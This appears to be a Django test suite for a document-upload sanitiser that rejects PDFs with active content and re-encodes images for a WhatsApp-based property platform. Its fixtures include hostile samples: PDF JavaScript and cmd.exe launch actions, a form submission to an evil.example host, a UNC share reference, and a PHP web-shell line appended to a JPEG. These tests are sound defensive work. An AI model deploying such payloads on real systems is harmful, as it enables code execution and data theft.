"""
KI-058 — verification document uploads (ADR-076): the type is sniffed from the
bytes and must match the declared one, image documents are re-encoded, PDFs
with active content (or that cannot be inspected) are refused. Covers
``apps.core.documents``, ``validate_document``, the WhatsApp router (document
OCR, chat images, listing photos) and the WhatsApp media archiver.
"""
import io
import shutil
import tempfile
import zlib
from unittest.mock import MagicMock, patch

from django.core.files.uploadedfile import SimpleUploadedFile
from django.test import SimpleTestCase, TestCase, override_settings
from PIL import Image
from rest_framework import serializers

from apps.core import documents as D
from apps.core.documents import DocumentRejected, check_pdf, sanitize_document, sniff_document
from apps.core.validators import validate_document
from apps.whatsapp.media_services import MediaCorruptedError, WhatsAppMediaDownloader
from apps.whatsapp.router import MessageRouter
from tests.factories import make_client, make_property
from tests.test_image_uploads import GPS_TAG, _jpeg, _png

PHONE = '923001238800'


def _pdf(*objects: bytes, tail: bytes = b'') -> bytes:
    """A small PDF: catalog + page + the given extra objects (numbered from 4)."""
    body = [b'1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n',
            b'2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj\n',
            b'3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] >>\nendobj\n']
    body += [b'%d 0 obj\n' % (i + 4) + o + b'\nendobj\n' for i, o in enumerate(objects)]
    return b'%PDF-1.7\n%\xe2\xe3\xcf\xd3\n' + b''.join(body) + b'trailer\n<< /Root 1 0 R >>\n%%EOF\n' + tail


def _stream(dictionary: bytes, data: bytes) -> bytes:
    return dictionary[:-2] + b' /Length %d >>\nstream\n' % len(data) + data + b'\nendstream'


def _objstm(inner: bytes, filt: bytes = b'/FlateDecode') -> bytes:
    data = zlib.compress(inner) if filt == b'/FlateDecode' else inner
    return _stream(b'<< /Type /ObjStm /N 1 /First 4 /Filter ' + filt + b' >>', data)


class SniffAndPdfTest(SimpleTestCase):
    def test_sniff(self):
        self.assertEqual(sniff_document(b'%PDF-1.4\n'), 'application/pdf')
        self.assertEqual(sniff_document(_jpeg()[:16]), 'image/jpeg')
        self.assertEqual(sniff_document(_png()[:16]), 'image/png')
        self.assertIsNone(sniff_document(b'MZ\x90\x00'))                      # a Windows executable

    def test_plain_pdf_passes_unchanged(self):
        data = _pdf(b'<< /Type /Annot /Subtype /Link /A << /S /URI /URI (https://example.com) >> >>')
        doc = sanitize_document(data, 'application/pdf')
        self.assertEqual((doc.data, doc.content_type, doc.size), (data, 'application/pdf', len(data)))
        self.assertTrue(doc.content.name.endswith('.pdf') and len(doc.content.name) == 36)

    def test_open_action_to_a_page_is_allowed(self):
        check_pdf(_pdf(b'<< /OpenAction [3 0 R /FitH null] >>'))

    def test_active_content_is_refused(self):
        for obj in (b'<< /S /JavaScript /JS (app.alert(1)) >>',
                    b'<< /OpenAction << /S /Launch /F (cmd.exe) >> >>',
                    b'<< /Type /Filespec /EF << /F 9 0 R >> /Names << /EmbeddedFiles 9 0 R >> >>',
                    b'<< /S /SubmitForm /F (https://evil.example) >>',
                    b'<< /S /GoToR /F (\\\\\\\\host\\\\share\\\\x.pdf) >>',
                    b'<< /AcroForm << /XFA 9 0 R >> >>',
                    b'<< /Type /RichMedia >>'):
            with self.subTest(obj=obj), self.assertRaises(DocumentRejected):
                check_pdf(_pdf(obj))

    def test_hex_escaped_names_are_decoded(self):
        with self.assertRaises(DocumentRejected):
            check_pdf(_pdf(b'<< /S /J#61va#53cript /J#53 (x) >>'))

    def test_embedded_file_stream_is_refused(self):
        with self.assertRaises(DocumentRejected):
            check_pdf(_pdf(_stream(b'<< /Type /EmbeddedFile >>', b'MZ\x90\x00payload')))

    def test_names_hidden_in_a_compressed_object_stream_are_found(self):
        with self.assertRaises(DocumentRejected):
            check_pdf(_pdf(_objstm(b'9 0 << /S /JavaScript /JS (x) >>')))
        check_pdf(_pdf(_objstm(b'9 0 << /Type /Font /Subtype /Type1 >>')))      # a harmless one passes

    def test_object_stream_with_another_filter_is_refused(self):
        with self.assertRaises(DocumentRejected):
            check_pdf(_pdf(_objstm(b'9 0 << >>', filt=b'/LZWDecode')))

    def test_inflate_budget(self):
        with patch.object(D, 'PDF_INFLATE_BUDGET', 1000), self.assertRaises(DocumentRejected):
            check_pdf(_pdf(_objstm(b' ' * 5000)))

    def test_damaged_object_stream_is_refused(self):
        with self.assertRaises(DocumentRejected):
            check_pdf(_pdf(_stream(b'<< /Type /ObjStm /Filter /FlateDecode >>', b'not zlib')))

    def test_text_past_a_direct_length_is_inspected(self):
        smuggled = b'<< /Length 3 >>\nstream\nabc\nendobj 9 0 obj << /S /JavaScript /JS (x) >> endobj\nendstream'
        with self.assertRaises(DocumentRejected):
            check_pdf(_pdf(smuggled))
        stream_bytes = b'\x00/JS)\xff' * 3                                    # binary that merely looks like a name
        check_pdf(_pdf(_stream(b'<< /Filter /DCTDecode >>', stream_bytes)))

    def test_encrypted_pdf_is_refused(self):
        data = _pdf().replace(b'<< /Root 1 0 R >>', b'<< /Root 1 0 R /Encrypt 9 0 R >>')
        with self.assertRaisesMessage(DocumentRejected, 'Password-protected'):
            check_pdf(data)

    def test_structure(self):
        with self.assertRaises(DocumentRejected):
            check_pdf(b'junk' + _pdf())                       # header not at offset 0 (polyglot)
        with self.assertRaises(DocumentRejected):
            check_pdf(_pdf()[:-7])                            # truncated, no %%EOF
        with self.assertRaises(DocumentRejected):
            check_pdf(_pdf(tail=b'A' * 2000))                 # a payload appended after %%EOF


class SanitizeDocumentTest(SimpleTestCase):
    def test_image_is_re_encoded_without_metadata(self):
        raw = _jpeg(tail=b'<?php system($_GET[c]); ?>')
        doc = sanitize_document(raw, 'image/jpeg')
        self.assertEqual(doc.content_type, 'image/jpeg')
        self.assertNotIn(b'php', doc.data)
        self.assertNotIn(b'SecretCam', doc.data)
        out = Image.open(io.BytesIO(doc.data))
        self.assertNotIn(GPS_TAG, out.getexif())

    def test_declared_type_must_match(self):
        for data, declared in ((_pdf(), 'image/jpeg'), (_jpeg(), 'application/pdf'), (_png(), 'image/jpeg')):
            with self.subTest(declared=declared), self.assertRaisesMessage(DocumentRejected, 'does not match'):
                sanitize_document(data, declared)
        self.assertEqual(sanitize_document(_jpeg(), 'image/jpg; q=1').content_type, 'image/jpeg')   # alias
        self.assertEqual(sanitize_document(_jpeg()).content_type, 'image/jpeg')                     # none declared

    def test_unsupported_empty_large_and_broken(self):
        for data, msg in ((b'GIF89a....', 'Unsupported'), (b'', 'Empty'), (b'%PDF-' + b'x' * 50, 'too large')):
            with self.subTest(msg=msg), self.assertRaisesMessage(DocumentRejected, msg):
                sanitize_document(data, max_bytes=40)
        with self.assertRaisesMessage(DocumentRejected, 'not a valid image'):
            sanitize_document(_jpeg()[:40])

    def test_reads_a_file_object(self):
        f = io.BytesIO(_pdf())
        f.read(3)                                             # position is reset before reading
        self.assertTrue(sanitize_document(f).is_pdf)


class ValidateDocumentTest(SimpleTestCase):
    def test_returns_clean_copy(self):
        doc = validate_document(SimpleUploadedFile('scan.jpg', _jpeg(), content_type='image/jpeg'))
        self.assertNotIn(b'SecretCam', doc.data)

    def test_errors_are_validation_errors(self):
        for name, data, ctype in (('x.exe', b'MZ', 'application/x-msdownload'),       # declared type
                                  ('fard.pdf', _jpeg(), 'application/pdf'),           # mislabelled
                                  ('fard.pdf', _pdf(b'<< /JS (x) >>'), 'application/pdf')):
            with self.subTest(name=name, ctype=ctype), self.assertRaises(serializers.ValidationError) as cm:
                validate_document(SimpleUploadedFile(name, data, content_type=ctype))
            self.assertIn('document', cm.exception.detail)


class RouterImageTest(TestCase):
    def setUp(self):
        self.user = make_client(phone='+' + PHONE)

    def _handle(self, data, mime, caption='verify fard'):
        agent = MagicMock()
        agent.verify_document_image.return_value = 'summary'
        agent.chat_with_image.return_value = 'chat'
        with patch('apps.ai.agent.get_agent', return_value=agent):
            reply = MessageRouter._handle_image(PHONE, data, mime, caption, self.user)
        return reply, agent

    def test_document_image_reaches_ocr_re_encoded(self):
        reply, agent = self._handle(_jpeg(), 'image/jpeg')
        self.assertEqual(reply, 'summary')
        sent, mime = agent.verify_document_image.call_args.args[1:3]
        self.assertEqual(mime, 'image/jpeg')
        self.assertNotIn(b'SecretCam', sent)
        self.assertNotIn(GPS_TAG, Image.open(io.BytesIO(sent)).getexif())

    def test_chat_image_is_re_encoded_too(self):
        reply, agent = self._handle(_png(), 'image/png', caption='nice house?')
        self.assertEqual(reply, 'chat')
        self.assertNotIn(b'secret text chunk', agent.chat_with_image.call_args.args[1])

    def test_mislabelled_or_broken_files_are_refused_before_the_llm(self):
        for data, mime in ((_pdf(), 'image/jpeg'), (b'MZ\x90\x00', 'image/png'), (_jpeg()[:40], 'image/jpeg')):
            with self.subTest(mime=mime):
                reply, agent = self._handle(data, mime)
                self.assertIn("can't accept that file", reply)
                agent.verify_document_image.assert_not_called()

    def test_document_refusal(self):
        self.assertIsNone(MessageRouter._document_refusal(_pdf(), 'application/pdf'))
        self.assertIn('scripts', MessageRouter._document_refusal(_pdf(b'<< /JS (x) >>'), 'application/pdf'))
        self.assertIn('does not match', MessageRouter._document_refusal(_jpeg(), 'application/pdf'))

    def _route_document(self, data, mime):
        # An agency's own number: the platform number reads no documents (owner 2026-12-09).
        from tests.factories import make_org
        make_org(name='Docs Agency', wa_phone_number_id='pn-docs')
        with patch.object(MessageRouter, '_download_media', return_value=(data, mime)), \
                patch('apps.whatsapp.router.get_wa_client') as client:
            client.return_value.send_text.return_value = {'messages': [{'id': 'out1'}]}
            MessageRouter.route({'id': 'in1', 'type': 'document',
                                 'document': {'id': 'm', 'mime_type': mime, 'caption': 'verify fard'}},
                                PHONE, 'pn-docs')
        return client.return_value.send_text

    def test_route_refuses_a_dangerous_pdf(self):
        send = self._route_document(_pdf(b'<< /S /Launch /F (x.exe) >>'), 'application/pdf')
        self.assertIn('scripts, attachments', send.call_args.args[1])


class ListingPhotoTest(TestCase):
    def setUp(self):
        self.media = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, self.media, True)
        o = override_settings(MEDIA_ROOT=self.media)
        o.enable()
        self.addCleanup(o.disable)
        self.user = make_client(phone='+' + PHONE)
        self.prop = make_property(owner=self.user)
        self.session = {'context': {'property_id': str(self.prop.pk), 'photo_count': 0}}

    def _send(self, data, mime='image/jpeg'):
        with patch('apps.whatsapp.sessions.SessionManager.update'):
            return MessageRouter._handle_listing_photo(PHONE, data, mime, self.user, self.session)

    def test_photo_is_sanitised_like_the_web_upload(self):
        reply = self._send(_jpeg(tail=b'PAYLOAD'))
        self.assertIn('Photo 1/5 added', reply)
        pi = self.prop.images.get()
        self.assertTrue(pi.image.name.endswith('.jpg'))
        self.assertEqual((pi.width, pi.height, len(pi.sha256), len(pi.dhash)), (64, 32, 64, 16))
        self.assertTrue(pi.thumbnail)
        with pi.image.open('rb') as f:
            stored = f.read()
        self.assertNotIn(b'SecretCam', stored)
        self.assertNotIn(b'PAYLOAD', stored)

    def test_bad_and_duplicate_photos_are_not_stored(self):
        self.assertIn("Couldn't use that photo", self._send(b'<html>not an image</html>'))
        self.assertEqual(self.prop.images.count(), 0)
        self._send(_jpeg())
        self.assertIn('already on your listing', self._send(_jpeg()))
        self.assertEqual(self.prop.images.count(), 1)


class MediaArchiveTest(SimpleTestCase):
    def test_images_are_cleaned_before_archiving(self):
        data, mime = WhatsAppMediaDownloader._clean(_jpeg(), 'image/jpeg')
        self.assertEqual(mime, 'image/jpeg')
        self.assertNotIn(b'SecretCam', data)

    def test_bad_documents_are_not_archived(self):
        for data, mime in ((_pdf(b'<< /JS (x) >>'), 'application/pdf'), (_pdf(), 'image/jpeg')):
            with self.subTest(mime=mime), self.assertRaises(MediaCorruptedError):
                WhatsAppMediaDownloader._clean(data, mime)

    def test_audio_and_clean_pdfs_pass_through(self):
        self.assertEqual(WhatsAppMediaDownloader._clean(b'OGG', 'audio/ogg'), (b'OGG', 'audio/ogg'))
        pdf = _pdf()
        self.assertEqual(WhatsAppMediaDownloader._clean(pdf, 'application/pdf'), (pdf, 'application/pdf'))

    @patch.object(WhatsAppMediaDownloader, '_cloudinary_configured', return_value=True)
    @patch.object(WhatsAppMediaDownloader, '_upload_to_cloudinary', return_value='https://cdn/x')
    @patch.object(WhatsAppMediaDownloader, '_fetch_bytes')
    @patch.object(WhatsAppMediaDownloader, '_resolve_url', return_value='https://wa/x')
    @patch.object(WhatsAppMediaDownloader, '_token', return_value='t')
    def test_download_archives_clean_bytes(self, _t, _r, fetch, upload, _c):
        fetch.return_value = _jpeg()
        r = WhatsAppMediaDownloader.download('m1', 'image/jpeg')
        archived = upload.call_args.args[0]
        self.assertEqual(archived, r.data)
        self.assertNotIn(b'SecretCam', archived)
        fetch.return_value = _pdf(b'<< /JS (x) >>')
        with self.assertRaises(MediaCorruptedError):
            WhatsAppMediaDownloader.download('m2', 'application/pdf')
        self.assertEqual(upload.call_count, 1)


class DocumentRefusalMetricTest(SimpleTestCase):
    """Refusals are counted by a fixed reason label (session 41 follow-up to KI-058)."""

    def _count(self, reason):
        from prometheus_client import REGISTRY
        return REGISTRY.get_sample_value('realtron_documents_rejected_total', {'reason': reason}) or 0.0

    def _refused(self, data, declared, reason):
        before = self._count(reason)
        with self.assertRaises(DocumentRejected) as ctx:
            sanitize_document(data, declared)
        self.assertEqual(ctx.exception.reason, reason)
        self.assertEqual(self._count(reason), before + 1)

    def test_reasons_are_counted(self):
        self._refused(b'', None, 'empty')
        self._refused(b'GIF89a......', None, 'unsupported_type')
        self._refused(_pdf(), 'image/png', 'type_mismatch')
        self._refused(_pdf(b'<< /S /JavaScript /JS (app.alert(1)) >>'), 'application/pdf', 'active_content')
        self._refused(_pdf(tail=b'junk' * 400), 'application/pdf', 'invalid_pdf')

    def test_accepted_document_is_not_counted(self):
        before = sum(self._count(r) for r in ('invalid_pdf', 'active_content', 'malware'))
        sanitize_document(_pdf(), 'application/pdf')
        self.assertEqual(sum(self._count(r) for r in ('invalid_pdf', 'active_content', 'malware')), before)
